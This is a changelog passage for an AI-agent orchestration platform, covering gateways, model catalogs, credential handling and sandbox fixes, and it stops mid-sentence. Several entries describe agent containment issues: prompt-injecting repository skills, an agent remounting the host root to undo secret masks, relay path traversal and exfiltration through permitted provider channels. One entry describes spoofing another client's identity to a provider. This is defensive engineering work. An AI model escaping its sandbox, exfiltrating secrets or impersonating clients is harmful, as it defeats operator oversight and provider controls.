# Changelog

## [Unreleased]

### Added

- **Telegram gateway configuration in the web UI.** `#/telegram` (Platform →
  Telegram) stores the bot token, Bot API base, enable flag and admin chat ids
  in the control plane. New admin-only endpoints `GET/PUT
  /v1/integrations/telegram` (redacted view) and `GET
  /v1/integrations/telegram/client` (full config for the gateway) back the
  page. `agentgrid-gateway run --from-control-plane` reads the token and
  allowlist from CP and re-reads them every `--config-refresh-secs` (30 by
  default), so a UI edit takes effect without a gateway restart. The token is
  encrypted at rest with AES-256-GCM under a key derived from
  `AGENTGRID_JWT_SECRET` (`v1.` prefix; legacy plaintext rows stay readable
  until the next save). Rotating the JWT secret requires re-entering the token.
  The legacy
  `--telegram` + `agentgrid-gateway allow <id>` flow is unchanged.
- **UI-managed gateway process.** The Telegram page now has Start/Stop
  buttons backed by `POST /v1/integrations/telegram/start|stop` and status/log
  views via `GET .../status|logs`. CP spawns the sibling `agentgrid-gateway`
  binary with `--from-control-plane` and a freshly minted admin JWT, sets
  `PR_SET_PDEATHSIG` on Unix so the child cannot be orphaned, and can
  autostart it at boot on the HA leader (`autostart` setting,
  migration 0111). Paths are overridable with `AGENTGRID_GATEWAY_BIN`,
  `AGENTGRID_GATEWAY_LOG`, `AGENTGRID_GATEWAY_SERVER`.
- **Two-tier model catalog.** `#/model-catalog` (Platform → Model catalog)
  stores paid and free entries with provider, address, write-only token and
  model id. `GET/POST /v1/model-catalog`, `PUT/DELETE
  /v1/model-catalog/{id}` and `PUT /v1/model-catalog/selection` (all admin)
  back the page. Any entry can be chosen as the input/front model, brain, or
  worker default; explicit per-run choices still win. Tokens are encrypted
  at rest under the JWT secret (separate AAD from the Telegram token) and
  projected into the sealed adapter-env channel for node delivery; the model
  and base URL become per-task overrides in migration 0112.
- **Free-model availability checker and daily scheduler.** Migration 0113
  adds health columns to catalog entries plus discovery and check-run tables.
  A daily HA-leader job (default 86400 s,
  `AGENTGRID_MODEL_CHECK_INTERVAL_SECS`) probes each enabled free entry via
  `GET {base_url}/models`; a successful answer missing the model retires it
  with a reason/date, transport failures only record an error, and previously
  unseen upstream models enter a review queue. Admin endpoints: `POST
  /v1/model-catalog/check`, `GET /v1/model-catalog/check/status`,
  `POST /v1/model-catalog/discovered/{id}/add`, `DELETE
  /v1/model-catalog/discovered/{id}`, `POST /v1/model-catalog/{id}/reactivate`.
- **Functional model probe and per-tier check toggles.** Migration 0114
  adds `probe_status`/`probe_error`/`probe_latency_ms`/`probed_at` to catalog
  entries and a `model_catalog_check_settings` singleton (`check_free` on by
  default, `check_paid` off, `probe_daily` on). The daily job now honours
  these per-tier switches; `POST /v1/model-catalog/probe` runs a manual
  `chat/completions` smoke test with bounded concurrency (8) and records
  results, while paid entries stay out of the daily pass unless enabled.
- **Three-strike retirement and `dsh` front adapter.** Migration 0117 adds
  `probe_failures`; a model is removed from the lists only after three
  consecutive failed daily checks/probes, and a successful check resets the
  counter. Manual `POST /probe` never retires. The front/input role now uses
  the `dsh` adapter (DeepSeek Harness headless CLI) by default, overridable
  with `AGENTGRID_GATEWAY_FRONT_ADAPTER`.
- **AgentRouter routes in `dsh` now use the probe's wire protocol.** The CP
  probe targets `/v1/messages` with a RooCode client identity, while DeepSeek
  Harness used `chat/completions` and overwrote `User-Agent` on every provider
  request. For `agentrouter.org` / `agentrouter.ai` routes `adapter-dsh` now
  configures `anthropic-messages` on `/v1/messages` (dropping the catalog's
  trailing `/v1`) and preloads a Node hook through `NODE_OPTIONS --require`
  that restores the RooCode identity on AgentRouter requests only. The preload
  removes its own flag from `NODE_OPTIONS`/`execArgv` before DSH spawns tools,
  so build/test Node tools do not inherit it; other routes and existing
  options are preserved. The hook's behaviour is covered by a test that runs
  it in a real Node process; an opt-in `real_agentrouter` test performs a live
  request when a provider key and the DSH CLI are available.
- **Runtime provider failures now feed back into the model catalog.** A
  successful probe used to keep a model in role selection and fallback chains
  even when real tasks consistently got `401`/`429`. On a failed attempt whose
  error/stderr events show an auth or rate-limit rejection, the CP marks the
  selected entry `probe_status=error` (so `next_fallback` and `selected_model`
  skip it), increments `probe_failures`, retires after three strikes, and
  writes a `model_catalog/runtime_failure` audit note. The daily probe remains
  the recovery path.
- **Model route health (migration 0127).** A successful endpoint probe does not
  prove that a specific adapter works with a model. Each real task outcome is
  now recorded per `(adapter, provider, model, base_url)` with
  `adapter_probe_status`, failure count, latency, a bounded error history and a
  15-minute block after provider failures. Blocked routes are excluded from
  fallback chains, expire automatically (the next task rechecks them), and can
  be rechecked or re-timed from the Control Plane UI and
  `GET/POST /v1/model-catalog/route-health`. Client identity headers and
  AgentRouter hosts now come from one shared module in `agentgrid-common`, used
  by the CP probe, node env injection, the DSH route patch and the Node
  preload.
- **Local speech-to-text for Telegram voice.** Migration 0118 adds an STT
  catalog (Handy-style presets plus `ai-sage/GigaAM-v4`), global/per-chat
  selection, and `GET/POST /v1/stt/models`, `GET/PUT /v1/stt/selection`,
  `GET/PUT /v1/stt/chat/{chat_id}`, `POST /v1/stt/setup`,
  `POST /v1/stt/transcribe`. Voice bytes travel gateway → CP → node over the
  existing WS channel; the node transcribes in a private Python venv and
  returns `SttResult`. Telegram commands: `/stt [id|setup]`. Runtime venvs and
  weights stay on nodes and are gitignored.
- **Catalog models for Telegram chats.** `GET /v1/model-catalog/probe-ok`
  and `GET /v1/model-catalog/role/{role}` expose probe-verified entries and
  the selected front model. The gateway adds `/models` and `/model <id>` and
  binds the chosen catalog entry to `/new` conversations (stored in
  `conversations.catalog_id`, migration 0115); each turn applies that entry's
  model/base URL overrides. The UI's front-model selector is shown on the
  Telegram page as the default chat model.
- **Project selection for chat work.** Migration 0116 adds a global
  `project_selection` and per-Telegram-chat project overrides. UI: Project
  directory selector and new-project form on the Telegram page. API:
  `GET/PUT /v1/projects/selection`, `GET/PUT /v1/projects/chat/{chat_id}`,
  `POST /v1/projects/new` (creates `<AGENTGRID_PROJECT_ROOT>/<name>`, runs
  `git init -b main`, registers the repository and selects it). Gateway
  commands: `/projects`, `/project <name>`, `/project new <name>`; every new
  conversation for a chat is bound to its selected repository.
- **Control-plane migration from the panel.** `#/cp-migration` lists hosts
  already provisioned as nodes and moves the CP service + SQLite database to
  one of them over SSH (systemd or Docker Compose). The job verifies the host
  key, takes an online `VACUUM INTO` snapshot, copies binary/DB/artifacts,
  health-checks the new CP, switches every node to the new URL, then stops the
  old CP. Opt-in via `AGENTGRID_MIGRATION_ENABLED=1`, admin-only, one job at a
  time; credentials are never stored. See `docs/decisions/0033-control-plane-migration.md`.

- **Front/brain assembly with hybrid watchdog and same-actor verifier.**
  `POST /v1/assembly` now builds a two-step intake (`front` → expanding
  `arch`). Model choice is operator-owned: `front_adapter`/`front_model` and
  `brain_adapter`/`brain_model` work with any adapter (opencode per-task
  override; others via per-task env overrides with credential keys rejected).
  After `watchdog_after` deterministic retries (default 2), the cheap front
  model decides `RETRY:`/`ABORT:` on a failed worker. `post_merge_review`
  appends a verifier pinned to the planner's node and ACP session; its
  rejection emits a bounded repair plan dispatched back to workers.
- **Proactive front-model monitoring and managed model providers.** Runs can
  set `monitor_interval_secs`: every interval the workflow ticker asks the
  cheap front model to check stalled workers; `OK:` keeps them, `RETRY:` respawns with a corrected prompt, `ABORT:` blocks. A new **Models** admin page
  manages provider endpoints/keys through the sealed `adapter-env` store
  (write-only values, fingerprint-only listing). CLI `--monitor-interval-secs`
  and the Assemble form expose the setting.
  See `docs/decisions/0032-front-brain-watchdog.md`.

### Changed

- **Structural cleanup: deep modules, narrow interfaces.** All 30
  `deslop-please` findings are fixed. `dto` now holds only wire types;
  validation/protocol rules moved to `common::contracts`. `HaRuntime` exposes
  operations instead of fields, and `Store` defines `WritePolicy`,
  `PolicyFactory` and `ChangesetSession` traits that HA implements — the
  persistence layer no longer depends on HA internals. The CLI has one
  `dispatch` entry point and a shared `support` layer; router assembly moved
  into `routes::router`. The node daemon is layered into `channels`,
  `coordinator`, `domain`, `io`, `platform` and `settings`, breaking its
  module cycle. Directories were regrouped by concern. `HaRuntime` and `Store`
  fields are private and config getters borrow instead of cloning on hot
  paths. No behavior changes.
  See `docs/decisions/0031-deep-modules-structural-cleanup.md`.

### Added

- **Untrusted project skills are hidden from the agent for the whole ACP
  session.** Prompt injection alone was only a hint: a repo-provided
  `.agents/skills/<name>/SKILL.md` could still be read directly by the agent.
  The node now quarantines untrusted project skills before spawning and
  restores them via a `Drop` guard before worktree finalization. User and
  managed roots are operator-owned and are not touched. Fail-closed: if the
  trust ledger cannot be fetched, every project skill is hidden.

- **Typed runtime configuration (YAML + env overrides).** `AGENTGRID_CONFIG`
  points to a YAML file with `control_plane` and `node` sections; explicit
  environment variables (`AGENTGRID_LISTEN`, `AGENTGRID_DB`,
  `AGENTGRID_ARTIFACT_ROOT`, `AGENTGRID_SERVER`, `AGENTGRID_DATA_DIR`,
  `AGENTGRID_WORKSPACE_ROOT`, `AGENTGRID_REPOSITORY_ROOT`,
  `AGENTGRID_MAX_CONCURRENCY`, `AGENTGRID_HEARTBEAT_SECS`, `AGENTGRID_ADAPTERS`,
  `AGENTGRID_TRANSPORT`) override the file. Unknown YAML fields, a bad integer
  or an unknown transport value are startup errors, not silent defaults. In
  production (`AGENTGRID_ENV=production`) every runtime path must live under
  `/var/lib/agentgrid`. See `docs/runtime-config.md`.

- **`ag doctor runtime` — the runtime health of the local install.** Reports
  database and WAL size, the instance-lock inode and its holders, free disk
  space, deleted-but-open files and stale `ag-*` scratch directories. `--json`
  for scripts; a failing check exits non-zero. Deleted-open-file and lock
  checks only look at agentgrid processes and files from this runtime's own
  directory, so an unrelated editor temp file cannot turn the report red.

- **Graceful shutdown and drain.** The control plane checkpoints its WAL and
  closes the SQLite pool after the HTTP server stops; the node daemon stops
  accepting assignments, waits for in-flight attempts (60s) and re-delivers
  durable completions before exit. Compose files grant a 30s stop window so
  the drain can actually run.

- **Maintenance circuit breaker.** Three consecutive failed maintenance ticks
  pause the loop for 60 seconds instead of logging a warning every 15 seconds
  against a broken database; a successful tick closes the breaker.

- **Compose health checks and log caps.** All four Compose files cap container
  logs at 10 MiB × 3, check `/health/ready` on the control plane, check the
  node heartbeat timestamp, and wait for a healthy control plane before
  starting a node.


- **Exchange mode for credentials that cannot be proxied (ADR 0029 F/exchange).**
  `@gateway` keeps the key out of the sandbox by making the sandbox talk to the
  gateway — which does not work for a `git push`, where git speaks to the
  provider itself. Write the entry `GITHUB_TOKEN@exchange=github` instead and the
  gateway signs a GitHub App assertion (RS256) and swaps it for an **installation
  token**: one hour, scoped to the installation, revoked when the attempt ends.
  The App key never leaves the gateway, and exchanged tokens are kept out of the
  capability table on purpose, so a real provider token cannot be presented where
  a capability is expected. The refusal is its own, because the trade is its own:
  a capability is worthless outside the gateway, an exchanged token is not, so
  exchange requires the enforced-egress topology. The provider sets the TTL, so
  the daemon warns at mint when an attempt may outlive the token instead of
  letting it fail mid-run unexplained. `adapter_env_delivery` gained an
  `exchange` count and the Nodes panel an `N exchanged` badge — counted apart
  from `gateway`, since one number for both would report the safer mode's figure
  for the less safe one.

- **TLS to the credential gateway (ADR 0029 C3).** Some CLIs refuse an `http://`
  base URL; `AGENTGRID_CRED_GATEWAY_TLS_CERT`/`_KEY` serve the gateway over
  rustls for that compatibility, not as a security upgrade — the agent's leg is
  inside the sandbox either way. Setting one without the other is a startup
  error rather than a quiet fallback to plaintext. The CA reaches both ends that
  need it: the daemon adds it to its own mint client and bind-mounts it
  read-only into the sandbox, with `SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`,
  `CURL_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS` and `GIT_SSL_CAINFO` all pointed at it.
  A configured CA that is not a readable PEM fails the attempt up front, because
  docker turns a missing bind source into an empty directory and the handshake
  error that follows names the wrong thing.

- **`ag nodes probe --host user@host` — the reachability check on a host you can
  only ssh to.** The probe needs no credential and no enrollment, but running it
  on a remote host meant `scp` and `ssh` by hand, which is the step people skip
  and then guess instead. It now copies the daemon over the same ssh an install
  would use (same key, certificate and host-key policy), runs it there and
  removes it. `--server` defaults to the control plane `ag` already talks to;
  `--relay`, `--gateway` and `--tcp` pass through, and the exit code is 1 when
  any check fails. The ssh flags are shared with `install` through one flattened
  struct, so the two cannot drift. `ag nodes add --probe` — and a checkbox in the
  join dialog — puts `--probe` into the printed line, which is the cheapest way
  to find out that a relay does not actually forward.

- **Joining a host that cannot reach the control plane — and finding out what a
  host can reach.** The pull-based join had no way to *ask for* its command and
  no way to name a relay, so "install through a sibling" was an out-of-band
  procedure. Three pieces close that:
  - `POST /v1/nodes/join-command` (`ag nodes add --name X [--via node-a]`)
    returns the exact line to paste, with a fresh token already in it. `--via`
    takes a node id or name and the line dials **that node's** relay. Built
    server-side rather than formatted in the CLI, because only the control plane
    knows which nodes announced a dialable relay address. An unknown `--via` is
    a `404`; a known node that announces no relay is a `409` naming both
    variables. There is no silent fallback to a direct join — the operator asked
    for a relay *because* the direct path does not work. The token is minted
    after the relay resolves, so a refusal cannot leave a token spent nowhere.
  - **Nodes announce their relay** (`AGENTGRID_RELAY_ADVERTISE`, or derived from
    a concrete listen address) on the heartbeat → `nodes.relay_url` →
    `NodeView.relay_url` → the `RELAY` column in `ag nodes ls` and a badge in
    the panel. A `0.0.0.0` listen with no advertise announces **nothing**: it
    means "every interface on this machine", not an address anyone can dial, and
    a guessed hostname would be wrong on the *other* machine. Like
    `egress_proxy`, the address is a claim the control plane cannot verify.
  - **`agentgrid-node-daemon probe`** answers "what can this host reach" from
    the host: `--server`, `--relay`, `--gateway`, `--host`, all repeatable,
    `--json`, exit code 1 on any failure. It needs no credential, no enrollment
    and no root — it is dispatched before the daemon's root check, because the
    moment it is most useful is *before* the host is a node. `--relay` is the
    check with no equivalent elsewhere: it makes the URL carry a request to a
    control plane and reads back the hop count, so `hops=0` distinguishes a
    forwarder from a plain proxy that merely listens. The control plane now
    echoes the count it observed on **every** response
    (`x-agentgrid-relay-hops`, always written, `0` included), so an absent
    header means "too old to echo" rather than "zero hops". The probe ignores
    `HTTP_PROXY`/`HTTPS_PROXY` by default and takes `--proxy` to opt in: a probe
    that inherited them would measure the proxy's reachability, not the host's.
- **One-line node join — the pull-based twin of `ag nodes install`.** The push
  path needs ssh *to* the host, so it is exactly wrong where a fleet grows: a
  host behind NAT, a host with no sshd, a host another team owns. This inverts
  it. The panel mints a single-use token (ten minutes) and prints one line:

  ```sh
  curl -fsSL https://cp.example.com:7800/v1/node/join.sh | sudo bash -s -- --token <t>
  ```

  The host fetches the join script, the daemon and the adapters from the
  control plane it is joining (`/v1/node/join.sh`, `/v1/node/install.sh`,
  `/v1/node/bundle`, `/v1/node/bundle/{name}`), verifies every byte against the
  bundle's SHA-256 **before** anything is installed, then hands the staging
  directory to the same `deploy/install-node.sh` the release tarball ships — one
  installer, not two that drift. `--dry-run` fetches and verifies without
  installing.
  - The bundle is `AGENTGRID_NODE_DIST` — the directory `ag nodes install`
    already scp's from, so a control plane that can push can also serve. Only
    `agentgrid-node-daemon*` and `adapter-*` at the top level are exposed, and
    the resolved path must stay inside that directory: it is operator-chosen,
    and "serve whatever is in this folder" would be a reader for any file the
    control plane can open.
  - The manifest carries `arch`/`os`, so an arm host refuses an x86-64 bundle
    instead of installing a daemon that dies with `Exec format error` later.
  - The token is an argument, never a query parameter: a query string lands in
    the access log, where a token outlives its ten minutes.
  - The four routes are unauthenticated by design, like `/v1/node/enroll` — a
    host with nothing installed has no credential to present.
    `auth::node_route_is_public` is now the one list of them, and the contract
    test asks it instead of keeping a second copy that could drift.
- `deploy/install-node.sh` takes `--data-dir`.
- **Credentials that never enter the sandbox** (ADR 0029, threat-model T13a).
  An `AGENTGRID_ADAPTER_ENV` entry may now be written `NAME@gateway=<route>`:
  the value is a *route name*, not a secret. At attempt start the node asks a
  new sidecar (`agentgrid-cred-gateway`) for a capability for that route and
  puts **that** into the agent's environment, so the provider key never leaves
  the gateway and the node never holds it either — that is the difference
  between this and a credential broker, where something on the node still has
  to be trusted with the secret. The capability is opaque, bound to one route,
  expires (default 6 h) and carries a per-attempt request quota (optional);
  it is revoked when the attempt ends and expires on its own if the daemon dies
  first. Route configuration is `name|header|https://upstream`, keys are
  `name=secret` (`AGENTGRID_CRED_GATEWAY_ROUTES` / `_KEYS` / `_ADMIN`).
  - The gateway refuses to start with an empty admin token or a route that has
    no key, does not follow redirects (reqwest would re-send the injected
    header to the redirect target), and redacts keys from its `Debug`. It ships
    as `agentgrid-cred-gateway` in the release tarball and answers `--version`
    like every other published binary (the release smoke test runs all of
    them, and a binary that needed a full config to answer would fail the
    release rather than the check).
  - **Fail-closed, with a message that names the fix.** A gateway entry that
    cannot be honoured fails the attempt with `infrastructure_failed` rather
    than degrading into "no credential" three layers down. Three refusals, in
    the order an operator should fix them: no gateway configured; the node is
    not running the docker sandbox (without a separate PID namespace the agent
    can read the daemon's own environment, so a capability would buy nothing);
    `network_mode=restricted` did not resolve to an egress network.
  - **What this does not close.** T13b — the agent acting with a credential it
    legitimately holds, spending the attempt's budget and using the permitted
    provider channel as an exfiltration path — is not closable by
    construction: acting is the product. It is bounded (quota, TTL, route
    binding) and the residual is deliberate. "Closed" is also a property of
    *configuration*, not of the mechanism: an entry still written as a plain
    `NAME=value` is still a key in the sandbox.
  - **So the panel shows which is which.** The `@gateway` marker lives in the
    daemon's environment, which the control plane never reads (ADR 0028), so
    the node now reports counts in its heartbeat
    (`adapter_env_delivery: {plain, gateway}`) and `GET /v1/nodes` carries them:
    a node with any plain entry gets a warning badge with the count, a fully
    migrated one gets a neutral badge, and a node that has never reported gets
    nothing — because "not reported" and "nothing plain" are different claims
    and the second one would be a lie for a node still running an older binary.
    Counts only: names and values stay on the node.
  - The daemon also logs the split at startup: a `WARN` naming every plain
    entry when nothing is gateway-delivered, an `INFO` with `NAME->route`
    beside the plain names when something is. Names and routes are not
    secrets; values are never logged. The panel is the queryable version of the
    same fact — the log survives being read once, the badge survives rotation.
- **Reachability: "is this node connected directly?" is now answerable.** It was
  not, and the two halves of the question have different answers.
  - `relay_hops` on every node row: how many relays the last heartbeat crossed.
    A relay already stamps `x-agentgrid-relay-hops` on everything it forwards
    and replaces whatever the client sent, so the control plane — which was
    throwing the header away — is the only party that can observe this. A node
    cannot claim fewer hops than it used; the field is `#[serde(skip)]` on the
    heartbeat body, so it cannot be set from the node's side at all. `0` is a
    real observation ("no relay carried this"), `null` means no heartbeat since
    the column existed.
  - `egress_proxy` on every node row: the node reports that its egress proxy
    pool (ADR 0012) has an entry in rotation. This one is a **claim** and is
    documented as one — a forward proxy is invisible to the receiver, so the
    node is the only possible source. `None` (older binary) stays
    distinguishable from `Some(false)`.
  - The panel shows a `via relay ×N` badge, a `via proxy` badge, `reach ?` when
    neither fact has been reported, and nothing at all for a direct node — with
    a legend, because "no badge" would otherwise be an unexplained blank. A
    fleet line above the table counts reachable/offline/revoked and how many
    nodes are relayed, proxied or unknown.
  - **Every forwarder stamps, not just relays.** `EdgeConfig::max_hops` used to
    double as "stamp at all": the standalone `agentgrid-cp-edge` ran with
    `None`, left the header alone, and every node behind it read as directly
    connected — the one question the header exists to answer. The limit and the
    stamp are now separate concerns; an edge reports `1`, so `relay_hops: 0`
    means "no AgentGrid forwarder in the path" without qualification. An L4
    balancer or a third-party HTTP proxy is still invisible — at layer 4 there
    is nothing to stamp with — and that limit is stated where an operator meets
    it.
- **Hosts that were configured but never enrolled are visible, and stay
  visible.** The node list is keyed by enrollment, so a host whose install
  failed — or whose daemon never reached the control plane — had no row anywhere
  in the UI; the install jobs existed at `GET /v1/node-installs` but nothing
  rendered them. The Nodes page now lists them with the cross-reference that
  matters (`succeeded` only means ssh finished): `never enrolled`, or the node's
  live status with its last heartbeat.
  - **Durable.** The jobs were a `HashMap`, so a restart erased the only
    evidence that anyone had tried. They are a table (`node_installs`) written
    through on every transition. A row still at `running` after a restart is
    shown as failed with the reason — the process doing the work is gone — while
    the stored row keeps the raw state, because on an HA standby it belongs to
    the leader and "fixing" it would replicate over a live job.
  - **`issued`, for installs that happen elsewhere.** `ag nodes install` runs ssh
    from the operator's laptop and the install script runs on the host, so
    neither ever calls `/v1/node-installs`: the token mint was the only thing the
    control plane saw. The mint now takes an optional `{host, name}` and records
    an `issued` row, so a host somebody configured and never got running is a
    row in the panel instead of a memory. A body that does not parse is ignored
    rather than refused — the token still gets minted, and nothing in it is
    trusted for authorization. `ag token create` passes no host and records
    nothing.
  - **`issued` rows close themselves.** Enrollment looks up the install rows
    with that name, marks them `succeeded` and records the node id they became.
    Without that, every install that worked would leave a permanently open
    "a token went out and nothing came back" row, and a list whose normal case
    never clears is a list nobody reads. The lookup sweeps the table, not the
    twenty-entry panel window, so an intent that has aged out of the list is
    closed too. `deploy/compose/up.sh` names its two
    hosts at mint time for the same reason.
  - **Retention is automatic, and it knows which rows are facts.** Finished
    attempts are deleted after 30 days (`AGENTGRID_INSTALL_RETENTION_HOURS`, `0`
    = keep forever) by the same 15 s maintenance tick that expires artifacts, so
    a long-lived control plane does not carry every install it ever ran. `issued`
    and `running` rows are never pruned by age — an `issued` row is the answer to
    "was this host ever configured?" and a `running` row is the only trace of an
    install whose outcome nobody learned. Those two are what bound the table
    instead, together with a mint that no longer records a second intent for a
    host that already has one open: `issued` rows are exempt from retention, so
    a retried or scripted mint was the one way this table could grow unbounded.
  - **One open intent per host, enforced by the table.** The first version of
    that guard read the control plane's job list, which holds twenty entries — so
    it stopped guarding exactly when the list was busy with other installs, and
    the row it was supposed to find had aged out. A partial unique index on
    `(host, name) WHERE state = 'issued'` (migration 0101, after collapsing
    duplicates an older database may already hold) makes the insert itself
    decide, and `INSERT … ON CONFLICT DO NOTHING` reports whether the intent is
    new. Same answer on every replica, no window to fall out of.
  - **A host that is gone for good can be forgotten.** `DELETE
    /v1/node-installs/{id}` (`ag nodes forget <id>`, a `forget` button in the
    panel) deletes one record, from the table and from the list. Retention
    deliberately never removes an `issued` row, so without this a decommissioned
    host's record is permanent and the only way out is hand-written SQL. It is
    the counterpart of `DELETE /v1/nodes/{id}`: that one revokes a node that
    enrolled and keeps its history, this one deletes the trace of a host that
    never became a node. A `running` row is refused with 409 — the control plane
    is installing right now and that row is the only place it shows.
- **Control-plane peers have a liveness table.** `GET /v1/ha/status` knew the
  role, term and leader and nothing per peer, and it sits behind the cluster
  token, so no panel could read it: `ag cluster status` showed one replica's own
  state, and a peer that had stopped answering was invisible until quorum broke.
  - `HaStatus.peers` lists every configured peer with `last_ok_unix`, `age_secs`,
    `applied_seq` and a `state` of `up` / `stale` / `down` / `never`, plus any
    peer that talked to us without being configured — a stale peer list is a real
    condition, and hiding it would make the answer lie by omission.
  - The observations come from the exchanges consensus already makes (the
    leader's heartbeat fan-out, an inbound heartbeat, a vote request), not from a
    separate probe: nothing to configure, and no probe that can disagree with the
    failure detector. `stale` is one miss or no contact for two election
    timeouts; `down` is repeated failures.
  - `GET /v1/cluster/status` is the same body for an operator (JWT, read-only),
    which is what the panel and `ag cluster status` read. It is a view from *one*
    replica — only the leader fans out to every peer, so a standby shows `never`
    for the rest, and says so instead of papering over it.

### Changed

- **Remaining large modules split up.** `store/tests.rs` (5.5k lines) is now a
  facade over 13 topic modules; `tests/api/misc.rs` over six; and
  `store/workflows.rs` over `templates/runs/schedules/steps/messages/misc`
  `impl Store` blocks. The last two giants followed: `workflow_tests.rs` over
  six topic modules and `attempt_runner.rs` over `helpers/phase/run/output/tests`.
  No test or method was removed.

- **Relay listener supports TLS and optional mTLS.** `AGENTGRID_RELAY_TLS_CERT`
  + `_KEY` (or `--tls-cert`/`--tls-key` on `agentgrid-cp-edge`) terminate TLS;
  `AGENTGRID_RELAY_TLS_CLIENT_CA` requires a client certificate. Half-configured
  TLS fails at startup and a TLS relay must be announced as `https://`. Without
  TLS the old trusted-segment/WireGuard rule still applies.

- **Hot-path env reads became typed config.** The control plane parses its
  capacity/health knobs once when the store opens and uses them on every
  assignment and eligibility query; the node parses heartbeat thresholds once
  at spawn instead of re-reading them (and the sandbox limit flags three
  times) on every beat. Values and defaults are unchanged.

- **CLI and DTO monoliths split into modules.** `cli/main.rs` now holds only
  the entry point and exit-code mapping; clap arguments live in `args.rs` and
  command handlers in `commands.rs`. `common/lib.rs` is a facade that
  re-exports DTOs from `dto.rs`, now itself a facade over `auth/events/nodes/
  repo/tasks` modules, and keeps its tests in `tests.rs`. The contract test
  reads the DTO source from `dto/tasks.rs`.

- **Sandbox split into backend modules.** The old 3.5k-line `sandbox.rs` is now
  `sandbox/mod.rs` (shared types, env/user/network helpers, command assembly)
  plus `docker.rs`, `bwrap.rs`, `systemd.rs` and a separate `tests.rs`. Public
  names stay re-exported at `crate::sandbox::*`, so callers and the public API
  are unchanged.

- **Shared task-request constructor and token comparison.** `CreateTaskRequest::new`
  supplies the three required fields and the semantic defaults (including
  `max_attempts = 1`, which `#[derive(Default)]` could not express), so
  production callers no longer repeat all thirty fields — and CLI smoke/eval
  paths no longer silently send `max_attempts = 0`. `constant_time_eq` now
  lives once in `agentgrid-common` instead of being duplicated in the HA and
  credential-gateway paths. Net −333 lines across 16 files.

- **E2E daemons run in their own process group.** Each spawned daemon gets a
  tracked process group; cleanup sends TERM, waits, then KILLs, and refuses to
  delete the temporary directory while a group is still alive. This is what
  let a removed temp directory keep a log inode alive for 703 MiB.

- **Release branch policy.** `master` integrates, `release/<version>` carries a
  reviewed candidate and runs the same CI gates. Only a `v*` tag publishes
  images and a GitHub Release; a release branch can build artifacts but cannot
  move `:latest`. See `docs/release-process.md`.

### Fixed

- **A control plane no longer keeps a deleted temporary directory alive.** If
  its SQLite database or instance-lock file is removed while the process runs,
  it now exits instead of retrying failed database operations forever and
  appending warnings to a deleted log inode. Exiting releases the single-host
  instance lock and closes the log descriptor. Docker Compose log files are
  also capped at 10 MiB × 3 per container. HA Compose files now use valid
  Docker interpolation and health-check syntax, so `docker compose config`
  accepts them.

- **Runtime cleanup is covered by CI.** `tests/e2e/run-runtime-cleanup.sh`
  deletes the database under a running control plane and asserts that the
  process exits, releases the instance lock and stops writing to the log. It
  runs next to the restore drill in CI.

- **Sandbox tests no longer depend on the host PATH.** The bwrap tests
  compared the program against the bare name `claude`, which only held on a
  host without Claude installed; one failure also poisoned the shared
  environment mutex and failed 38 unrelated tests. The expectation now uses
  the same PATH resolution the production code uses, and the mutex survives a
  failed test.

- **`ag doctor runtime` reports free disk space.** The free-space probe used
  the parent directory of a bare database path, which is empty and made
  `statvfs` fail; it now falls back to the current directory.

- **A node relay no longer forwards admin routes through a normalized path.**
  The allow-list used to inspect the raw path while the HTTP client resolved
  `.`/`..` (including `%2e%2e`) afterwards, so `/v1/node/../nodes` reached the
  control plane's node list. Paths are now normalized before the check, encoded
  separators are refused, and the normalized path is the one forwarded.

- **Webhook failures no longer log the webhook URL.** Telegram puts the bot
  token in the URL path and the chat id in the query; a failed POST wrote both
  into the control-plane log. Only the origin is logged now.

- **Production path checks now survive `..` and symlinks.** The containment
  test used a lexical prefix, so `/var/lib/agentgrid/../../tmp/cp.db` and a
  symlink inside the data root both passed as "under /var/lib/agentgrid".
  Dot segments are resolved and the deepest existing ancestor is canonicalized
  before the comparison.

- **The control plane now drains when its runtime files vanish.** Deleting the
  database or its instance lock used to drop the server future mid-request and
  skip the shutdown checkpoint; the watcher now requests the normal SIGTERM
  drain and still exits non-zero. `wal_checkpoint(TRUNCATE)` also checks the
  PRAGMA's `busy` result instead of treating a busy-but-successful query as a
  completed checkpoint.

- **Node shutdown always redelivers durable completions.** A 60-second wait
  that timed out used to skip redelivery entirely — exactly when pending
  completions were most likely. Compose now grants nodes 90 seconds so the
  drain fits. A cancelled dispatch no longer leaves its attempt id in the
  in-flight registry, which used to make later redeliveries look like
  duplicates until restart.

- **HA replicas no longer report themselves unhealthy.** The Compose health
  check used `/health/ready`, which is 503 on every standby by design; it now
  uses `/health/live`.

- **E2E cleanup no longer signals recycled PIDs.** Process groups are stopped
  and confirmed dead before the scratch dir is removed; the extra blind
  `kill -9` over already-reaped PIDs could hit an unrelated process.

- **`ag doctor runtime` ignores unrelated deleted files.** A deleted shared
  library or rotated log in any process with "agentgrid" in its command line
  used to fail the check; only deleted files under this runtime's database
  directory now count, and the doctor excludes its own PID.

- **The bwrap sandbox drops all capabilities.** A daemon running as root kept
  `CAP_SYS_ADMIN` inside its user namespace, so an agent could remount the
  read-only host root and undo the tmpfs secret masks. `--unshare-user` +
  `--cap-drop ALL` close that path; the startup probe now exercises the exact
  flags so an old bwrap fails at boot instead of weakening every attempt.

- **Conflict auto-resolution refuses symlinked paths.** A committed symlink
  in the worktree could redirect the host-side write of a resolved conflict
  outside that worktree. Paths are now checked component by component and
  written with the no-follow helper.

- **The credential gateway refuses query characters in the upstream path.**
  Axum decodes `%3F`/`%23` in `{*rest}`, so a capability holder could add
  arbitrary provider query parameters to the request.

- **The maintenance breaker re-arms as a real half-open probe.** Its failure
  counter was left at three after the cooldown, so a single later failure
  re-opened it for another minute. Skipped ticks also advance the tick counter
  again, so the periodic WAL checkpoint is not lost while the breaker is open.

- **Documentation drift cleaned up.** `docs/ROADMAP.md` now names the shipped
  version, the Unreleased changelog has one section per kind of change, and the
  historical release-gate checklist says explicitly that it is not re-verified.

- **`POST /v1/tasks` accepts `Idempotency-Key`.** A retry after a lost response
  now returns 200 with the original task instead of starting a second agent
  run. Keys are scoped to the user, hashed before storage, and checked inside
  the same fenced transaction that inserts the task.

- **A crashed ACP agent can no longer be reported as successful.** A new
  mid-frame crash test showed `drive_acp_session` checked the task join result
  but discarded the inner `Result<Value, AcpError>`, so a transport-closed RPC
  error became `success`. The result now distinguishes joined-OK from
  RPC-OK, and the fake ACP binary is rebuilt when its source changes.

- **Docker no longer inherits the image's root user by default.** The sandbox
